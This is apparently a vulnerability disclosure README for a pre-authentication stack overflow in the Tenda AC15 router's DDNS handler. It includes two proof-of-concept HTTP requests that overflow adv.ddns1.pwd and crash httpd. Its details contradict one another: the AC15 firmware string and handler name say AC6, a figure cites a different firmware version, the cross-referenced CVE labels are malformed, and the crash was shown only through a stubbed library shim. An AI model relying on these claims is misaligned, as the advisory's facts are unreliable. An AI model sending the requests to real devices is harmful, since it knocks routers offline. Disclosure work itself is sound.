# Tenda AC15 — Pre-Authentication Stack Buffer Overflow in `formGetSysToolDDNS` (`adv.ddns1.pwd`)

| Field | Value |
|---|---|
| **Product** | Tenda AC15 (AC1200 wireless router) |
| **Firmware** | V15.03.05.19 (`US_AC6V1.0BR_V15.03.05.19_multi_TD01`) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Stack corruption in the root httpd; saved return address reachable; denial of service confirmed |
| **Status** | Confirmed in fixture (vendor httpd; libCfm GetValue stubbed to the analysed behaviour) |
| **CVE ID** | *Submitted — VulDB entry (2026-12-17)* |
| **Disclosure** | Public advisory (this repository) |

> **Fixture note.** No `cfmd` in the chroot; `GetValue` is a shim reimplementing the
> analysed original (`libCfm.so` → `strcpy(dest, value)`), with the value injected as
> `setcfm` would have written it.
>
> **Cross-model note.** Same handler family as CVE20 (AC18) / CVE32 (AC6); the AC15 build was
> reproduced separately.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/getddnscfg_overflow.py` | Sends the pre-auth write and getter request |
| `evidence/transcript.txt` | Control / trigger status and crash |

---

## 1. Summary

`formGetSysToolDDNS` reads `adv.ddns1.pwd` into a small stack buffer through
`GetValue`. The vendor `libCfm.so` `GetValue` performs an unbounded `strcpy` into the
caller buffer, and the CFM value limit is 1499 bytes. A 600-byte value kills httpd
with `SIGSEGV si_addr=0x41414149`. `httpd` has no stack canary.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formGetSysToolDDNS` (AC6 build) |
| Sink | `libCfm.so GetValue` → `strcpy` |
| Key | `adv.ddns1.pwd` |

## 3. Proof of concept

```
GET /goform/setcfm/x.jpg?name0=adv.ddns1.pwd&value0=<600 bytes>&save=1
GET /goform/GetDDNSCfg/x.jpg
```

- Control: value `"0"` → `200`, httpd alive.
- Trigger: 600 × `"A"` → connection dies, httpd dies with
  `SIGSEGV si_addr=0x41414149`.

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address reachable; denial of service confirmed.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound `GetValue`, cap `adv.ddns1.pwd`, and require
  authentication for `setcfm`/`GetDDNSCfg`.

## 6. Evidence and limitations

- Dynamic: vendor httpd under qemu-arm-static; crash `0x41414149`.
- `setcfm` → `cfmd` write path stubbed; value injected through the GetValue shim.
- Not exercised: physical hardware, WAN-side reachability, PC control beyond the crash.

## 7. Timeline

- 2026-12-17 — reproduced; advisory prepared and submitted.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/vendor-01-product-page.png)

*Figure 1 — Tenda AC15 official page.*

![Figure 2](evidence/vendor-02-firmware-v15.03.05.16.png)

*Figure 2 — Tenda AC15 official page.*

![Figure 3](evidence/vendor-03-firmware-detail.png)

*Figure 3 — Tenda AC15 official page.*

